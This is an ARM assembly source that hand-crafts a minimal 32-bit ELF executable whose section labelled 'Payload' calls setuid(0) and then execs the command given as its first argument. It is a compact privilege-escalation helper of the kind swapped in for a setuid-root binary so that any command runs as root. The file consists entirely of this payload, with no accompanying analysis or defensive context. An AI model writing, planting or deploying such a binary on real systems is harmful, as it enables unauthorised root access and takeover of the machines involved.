.section .text
.globl _start

// --- 32-bit ELF Header (52 bytes) ---
ehdr:
    .byte 0x7F, 0x45, 0x4c, 0x46 // "\x7fELF"
    .byte 1, 1, 1, 0             // 32-bit, little-endian, version 1
    .byte 0, 0, 0, 0, 0, 0, 0, 0
    .short 2                     // e_type: Executable
    .short 40                    // e_machine: ARM (0x28)
    .int 1                       // e_version
    .int 0x400054                // e_entry (0x400000 + 0x34 + 0x20)
    .int 0x34                    // e_phoff (Program Header offset = 52)
    .int 0                       // e_shoff
    .int 0x5000400               // e_flags: EF_ARM_EABI_VER5 | EF_ARM_VFP_FLOAT
    .short 52                    // e_ehsize
    .short 32                    // e_phentsize
    .short 1                     // e_phnum
    .short 0                     // e_shentsize
    .short 0                     // e_shnum
    .short 0                     // e_shstrndx

// --- Program Header (PT_LOAD, 32 bytes) ---
phdr:
    .int 1                       // p_type: PT_LOAD
    .int 0                       // p_offset
    .int 0x400000                // p_vaddr
    .int 0x400000                // p_paddr
    .int file_end - ehdr         // p_filesz
    .int file_end - ehdr         // p_memsz
    .int 5                       // p_flags: PF_R | PF_X
    .int 0x10000                 // p_align

// --- Payload ---
_start:
    // setuid(0)
    mov  r0, #0
    mov  r7, #23                 // SYS_setuid
    svc  #0

    // execve(argv[1], NULL, NULL)
    ldr  r0, [sp, #8]            // r0 = argv[1]  (skip argc + argv[0], 4 bytes each)
    mov  r1, #0                  // r1 = NULL
    mov  r2, #0                  // r2 = NULL
    mov  r7, #11                 // SYS_execve
    svc  #0

    // exit(0)
    mov  r0, #0
    mov  r7, #1                  // SYS_exit
    svc  #0

file_end:
